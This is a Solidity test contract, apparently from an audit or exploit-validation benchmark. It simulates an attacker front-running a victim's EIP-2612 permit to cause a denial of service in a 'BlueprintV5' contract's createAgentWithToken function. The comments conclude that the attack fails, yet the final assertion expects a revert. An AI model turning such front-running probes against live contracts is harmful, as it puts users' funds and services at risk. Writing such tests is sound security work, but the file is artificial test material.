// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9111_L04_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgentCall(address who, bytes32 pid) private returns (bool ok) {
        vm.prank(who);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid, "proposal", address(0), "url", address(mockToken)
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        _setupPayment();

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Before probe: victim's createAgentWithToken succeeds
        bool okBefore = _createAgentCall(victim, bytes32(uint256(1)));
        assertTrue(okBefore, "before probe failed");

        // Attacker attempts to front-run the EIP-2612 permit.
        // MockERC20 has no permit(), and BlueprintV5.payWithERC20 never calls permit().
        bytes memory permitData = abi.encodeWithSignature(
            "permit(address,address,uint256,uint256,uint8,bytes32,bytes32)",
            victim, address(blueprint), 100e18, block.timestamp + 1, 0, bytes32(0), bytes32(0)
        );
        vm.prank(attacker);
        (bool permitOk,) = address(mockToken).call(permitData);
        // No permit exists -> attacker cannot consume victim nonce
        assertFalse(permitOk, "permit unexpectedly exists");

        // After probe: fresh victim createAgentWithToken should revert if DoS existed
        bool okAfter = _createAgentCall(victim, bytes32(uint256(2)));
        assertFalse(okAfter, "after probe should have reverted - no permit front-run DoS");
    }
}
